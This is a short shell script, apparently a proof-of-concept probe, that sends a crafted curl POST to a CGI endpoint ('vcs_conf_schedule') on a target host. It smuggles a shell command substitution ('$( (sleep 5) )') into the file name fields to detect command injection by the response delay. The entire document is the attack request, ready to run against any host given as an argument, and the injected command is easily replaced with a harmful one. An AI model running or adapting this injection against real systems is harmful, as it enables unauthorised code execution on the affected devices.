#!/bin/sh
host=$1
curl -sk -X POST "https://${host}/awcuser/cgi-bin/vcs_conf_schedule" \
  -F 'conf_name=probe' \
  -F 'file_name=q$( (sleep 5) )z.txt' \
  -F 'file=@/dev/null;filename=q$( (sleep 5) )z.txt'
